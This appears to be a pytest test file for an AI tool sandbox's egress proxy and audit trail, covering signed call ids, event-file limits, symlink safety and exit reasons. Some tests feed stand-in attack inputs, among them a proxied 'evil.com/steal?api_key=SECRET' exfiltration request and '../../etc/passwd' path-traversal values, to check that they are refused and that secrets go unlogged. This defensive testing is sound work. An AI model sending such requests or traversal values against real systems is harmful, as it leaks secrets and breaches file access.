"""Audit trail of tool calls: call ids, exit reasons and egress events."""

import base64
import json
import os
import socket
import sys
import textwrap
import threading
import time

import pytest

from runner import egress, egress_events
from runner.egress import EgressDenied, mint_credentials, verify_grant
from runner.egress_proxy import EgressProxyServer
from runner.sandbox import SandboxConfig, SandboxError, ToolRun, run_tool

from .test_egress import KEY, _request

CALL = "c" * 32


class TestCallIdInCredentials:
    def test_round_trip(self):
        user, pw = mint_credentials(KEY, ["a.com"], 60, call_id=CALL)
        grant = verify_grant(KEY, user, pw)
        assert grant.call_id == CALL

    def test_no_call_id_is_still_valid(self):
        user, pw = mint_credentials(KEY, ["a.com"], 60)
        assert verify_grant(KEY, user, pw).call_id is None

    @pytest.mark.parametrize("bad", ["../x", "C" * 32, 5, "c" * 31])
    def test_malformed_call_id_is_refused_even_if_signed(self, bad):
        body = json.dumps({"h": ["a.com"], "exp": 9999999999, "c": bad})
        user = egress.TOKEN_PREFIX + egress._b64(body.encode())
        with pytest.raises(EgressDenied):
            verify_grant(KEY, user, egress._sign(KEY, user))


class TestEventFiles:
    def test_record_and_collect(self, tmp_path):
        egress_events.record(tmp_path, CALL, "a.com", 443, True)
        egress_events.record(tmp_path, CALL, "b.com", 22, False, "not allowed")
        events = egress_events.collect(tmp_path, CALL)
        assert events == [
            {"host": "a.com", "port": 443, "allowed": True, "reason": ""},
            {"host": "b.com", "port": 22, "allowed": False, "reason": "not allowed"},
        ]
        assert list(tmp_path.iterdir()) == []  # collected files are removed
        assert egress_events.collect(tmp_path, CALL) == []

    def test_bad_ids_never_touch_the_filesystem(self, tmp_path):
        for bad in ("../../etc/passwd", "", None, "C" * 32):
            egress_events.record(tmp_path, bad, "a.com", 443, True)
            assert egress_events.collect(tmp_path, bad) == []
        assert list(tmp_path.iterdir()) == []

    def test_size_and_count_caps(self, tmp_path):
        for _ in range(2000):
            egress_events.record(tmp_path, CALL, "x" * 300, 443, False, "r" * 300)
        assert (tmp_path / f"{CALL}.jsonl").stat().st_size <= egress_events.MAX_FILE_BYTES
        events = egress_events.collect(tmp_path, CALL)
        assert 0 < len(events) <= egress_events.MAX_EVENTS
        assert len(events[0]["host"]) == 255 and len(events[0]["reason"]) == 200

    def test_garbage_lines_are_skipped(self, tmp_path):
        (tmp_path / f"{CALL}.jsonl").write_bytes(
            b'not json\n[1]\n{"host": "a.com", "port": "443", "allowed": "yes"}\n'
        )
        assert egress_events.collect(tmp_path, CALL) == [
            {"host": "a.com", "port": None, "allowed": False, "reason": ""}
        ]

    def test_symlink_is_not_followed(self, tmp_path):
        target = tmp_path / "target"
        target.write_text("keep")
        (tmp_path / f"{CALL}.jsonl").symlink_to(target)
        egress_events.record(tmp_path, CALL, "a.com", 443, True)
        assert target.read_text() == "keep"

    def test_sweep_removes_only_old_files(self, tmp_path):
        old, new = tmp_path / f"{'a' * 32}.jsonl", tmp_path / f"{'b' * 32}.jsonl"
        old.write_text("")
        new.write_text("")
        os.utime(old, (time.time() - 7200, time.time() - 7200))
        assert egress_events.sweep(tmp_path) == 1
        assert not old.exists() and new.exists()

    def test_no_directory_means_no_events(self):
        egress_events.record(None, CALL, "a.com", 443, True)
        assert egress_events.collect(None, CALL) == []


@pytest.fixture
def audited_proxy(tmp_path):
    server = EgressProxyServer(("127.0.0.1", 0), KEY, events_dir=str(tmp_path))
    upstream = socket.socket()
    upstream.bind(("127.0.0.1", 0))
    upstream.listen()
    server.resolve = lambda host, port: [
        (socket.AF_INET, ("127.0.0.1", upstream.getsockname()[1]))
    ]
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield server.server_address[1], tmp_path
    server.shutdown()
    server.server_close()
    upstream.close()


def _auth(hosts, call_id=CALL):
    user, pw = mint_credentials(KEY, hosts, 60, call_id=call_id)
    return base64.b64encode(f"{user}:{pw}".encode()).decode()


class TestProxyRecordsEvents:
    def test_refused_host_is_recorded_for_the_call(self, audited_proxy):
        port, events_dir = audited_proxy
        out = _request(
            port,
            b"CONNECT evil.com:443 HTTP/1.1\r\n"
            + f"Proxy-Authorization: Basic {_auth(['api.example.com'])}\r\n\r\n".encode(),
        )
        assert out.startswith(b"HTTP/1.1 403")
        assert egress_events.collect(events_dir, CALL) == [
            {"host": "evil.com", "port": 443, "allowed": False,
             "reason": "not in the tool's allowed hosts"}  # fmt: skip
        ]

    def test_url_path_and_query_are_never_recorded(self, audited_proxy):
        port, events_dir = audited_proxy
        _request(
            port,
            b"GET http://evil.com/steal?api_key=SECRET HTTP/1.1\r\n"
            + f"Proxy-Authorization: Basic {_auth(['api.example.com'])}\r\n\r\n".encode(),
        )
        raw = (events_dir / f"{CALL}.jsonl").read_text()
        assert "SECRET" not in raw and "steal" not in raw
        assert json.loads(raw)["host"] == "evil.com"

    def test_bad_credentials_record_nothing(self, audited_proxy):
        port, events_dir = audited_proxy
        out = _request(port, b"CONNECT evil.com:443 HTTP/1.1\r\n\r\n")
        assert out.startswith(b"HTTP/1.1 407")
        assert list(events_dir.iterdir()) == []


FAKE_DOCKER = textwrap.dedent(
    """\
    import json, sys
    if sys.argv[1] != "run":
        sys.exit(0)
    code = json.load(sys.stdin)["code"]
    if code == "ok":
        print(json.dumps({"status": "success", "result": 42}))
    elif code == "raise":
        print(json.dumps({"status": "error", "error": "ValueError: boom"}))
    elif code == "slow":
        print(json.dumps({"status": "error", "error": "Tool timed out"}))
    elif code == "oom":
        sys.exit(137)
    elif code == "nostart":
        sys.exit(125)
    elif code == "big":
        sys.stdout.write("x" * 1_100_000)
    else:
        sys.exit(1)
    """
)


@pytest.fixture
def fake_cfg(tmp_path):
    script = tmp_path / "fake_docker.py"
    script.write_text(FAKE_DOCKER)
    wrapper = tmp_path / "docker"
    wrapper.write_text(f"#!/bin/sh\nexec {sys.executable} {script} \"$@\"\n")
    wrapper.chmod(0o755)
    events = tmp_path / "events"
    events.mkdir()
    return SandboxConfig(docker_bin=str(wrapper), egress_key=KEY, events_dir=str(events))


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX shell wrapper")
class TestExitReasons:
    def test_success(self, fake_cfg):
        run = run_tool(fake_cfg, "ok", {}, {})
        assert isinstance(run, ToolRun) and run.result == 42 and run.egress == []

    @pytest.mark.parametrize(
        "code,reason",
        [
            ("raise", "error"),
            ("slow", "timeout"),
            ("oom", "killed"),
            ("nostart", "start_failed"),
            ("big", "output_too_large"),
            ("other", "crashed"),
        ],
    )
    def test_reasons(self, fake_cfg, code, reason):
        with pytest.raises(SandboxError) as e:
            run_tool(fake_cfg, code, {}, {})
        assert e.value.reason == reason

    def test_network_refused_without_hosts(self, fake_cfg):
        with pytest.raises(SandboxError) as e:
            run_tool(fake_cfg, "ok", {}, {}, network=True, allowed_hosts=[])
        assert e.value.reason == "refused"

    def test_egress_events_come_back_with_the_result(self, fake_cfg):
        egress_events.record(fake_cfg.events_dir, CALL, "evil.com", 443, False, "x")
        run = run_tool(fake_cfg, "ok", {}, {}, network=True,
                       allowed_hosts=["a.com"], call_id=CALL)  # fmt: skip
        assert run.egress == [
            {"host": "evil.com", "port": 443, "allowed": False, "reason": "x"}
        ]

    def test_egress_events_come_back_with_an_error(self, fake_cfg):
        egress_events.record(fake_cfg.events_dir, CALL, "evil.com", 443, False, "x")
        with pytest.raises(SandboxError) as e:
            run_tool(fake_cfg, "raise", {}, {}, network=True,
                     allowed_hosts=["a.com"], call_id=CALL)  # fmt: skip
        assert e.value.egress[0]["host"] == "evil.com"

    def test_bad_call_id_is_replaced(self, fake_cfg):
        # A malformed id never reaches the credentials or the event files.
        run = run_tool(fake_cfg, "ok", {}, {}, call_id="../../x")
        assert run.result == 42
